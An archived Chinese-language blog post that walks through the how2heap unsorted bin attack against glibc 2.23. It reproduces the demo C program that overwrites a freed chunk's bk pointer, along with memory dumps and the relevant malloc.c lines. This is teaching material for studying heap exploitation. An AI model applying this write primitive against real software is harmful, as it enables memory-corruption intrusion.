---
title: how2heap - unsorted bin attack
author: '0x3f97'
blog_name: '0x3f97'
blog_url: https://0x3f97.github.io/
source_url: https://0x3f97.github.io/how2heap/2018/02/07/unsorted-bin-attack
published_at: '2018-02-07'
archived_at: '2027-01-02'
category: 03-binary-reverse
tags: []
summary: Overview
license: 版权归原作者所有
content_hash: sha256:6af12dc85f86954875d8988c037aedb69c2ab1cd9fe19997eea826474d7afaab
---

> **原文标题**：how2heap - unsorted bin attack
> **作者 / 博客**：0x3f97（[0x3f97](https://0x3f97.github.io/)）
> **原文链接**：<https://0x3f97.github.io/how2heap/2018/02/07/unsorted-bin-attack>
> **发布日期**：2018-02-07 ｜ **归档日期**：2027-01-02
> **版权声明**：本文归档仅用于网络安全技术学习与防原链接失效备份，版权归原作者所有。如原作者不希望被收录，请提交 Issue，我们将第一时间移除。

---

# Overview

- [unsorted_bin_attack](https://github.com/shellphish/how2heap/blob/master/unsorted_bin_attack.c)

```
#include <stdio.h>
#include <stdlib.h>

int main(){
	fprintf(stderr, "This file demonstrates unsorted bin attack by write a large unsigned long value into stack\n");
	fprintf(stderr, "In practice, unsorted bin attack is generally prepared for further attacks, such as rewriting the "
		   "global variable global_max_fast in libc for further fastbin attack\n\n");

	unsigned long stack_var=0;
	fprintf(stderr, "Let's first look at the target we want to rewrite on stack:\n");
	fprintf(stderr, "%p: %ld\n\n", &stack_var, stack_var);

	unsigned long *p=malloc(400);
	fprintf(stderr, "Now, we allocate first normal chunk on the heap at: %p\n",p);
	fprintf(stderr, "And allocate another normal chunk in order to avoid consolidating the top chunk with"
           "the first one during the free()\n\n");
	malloc(500);

	free(p);
	fprintf(stderr, "We free the first chunk now and it will be inserted in the unsorted bin with its bk pointer "
		   "point to %p\n",(void*)p[1]);

	//------------VULNERABILITY-----------

	p[1]=(unsigned long)(&stack_var-2);
	fprintf(stderr, "Now emulating a vulnerability that can overwrite the victim->bk pointer\n");
	fprintf(stderr, "And we write it with the target address-16 (in 32-bits machine, it should be target address-8):%p\n\n",(void*)p[1]);

	//------------------------------------

	malloc(400);
	fprintf(stderr, "Let's malloc again to get the chunk we just free. During this time, target should has already been "
		   "rewrite:\n");
	fprintf(stderr, "%p: %p\n", &stack_var, (void*)stack_var);
}
```

# Unsorted Bin Attack

这项攻击的主要效果是向内存中一个地址写一个很大的值，一般用作后续攻击的铺垫，比如修改全局变量 global_max_fast，
使定义 fastbin 的最大值更大，用于 fastbin attack。

程序目标为栈上的一个变量，首先 malloc 一块 smallbin 或 largebin 大小的 chunk。

```
	unsigned long stack_var=0;

	unsigned long *p=malloc(400);

0x602000:   0x00000000  0x00000000  0x000001a1  0x00000000
0x602010:   0x00000000  0x00000000  0x00000000  0x00000000
0x602020:   0x00000000  0x00000000  0x00000000  0x00000000
0x602030:   0x00000000  0x00000000  0x00000000  0x00000000
0x602040:   0x00000000  0x00000000  0x00000000  0x00000000
...
```

然后释放掉它，模拟漏洞改写 `victim->bk` 指针为目标地址上方。

```
	malloc(500);    // “隔层”

	free(p);

	p[1]=(unsigned long)(&stack_var-2);

0x602000:   0x00000000  0x00000000  0x000001a1  0x00000000
0x602010:   0xf7dd1b78  0x00007fff  0xffffdd68  0x00007fff -> target addr
0x602020:   0x00000000  0x00000000  0x00000000  0x00000000    - 2*(size_t)
0x602030:   0x00000000  0x00000000  0x00000000  0x00000000
0x602040:   0x00000000  0x00000000  0x00000000  0x00000000
...
```

再 malloc 一次即可。

```
    malloc(400);

...
0x7fffffffdd68: 0x00400828  0x00000000  0x00400890  0x00000000
0x7fffffffdd78: 0xf7dd1b78  0x00007fff  0x00602010  0x00000000
...

...
/* remove from unsorted list */
unsorted_chunks (av)->bk = bck;
bck->fd = unsorted_chunks (av);
...

(glibc-2.23: malloc.c # 3515)
```

运行结果：

![unsorted_bin_attack](./images/01.webp)
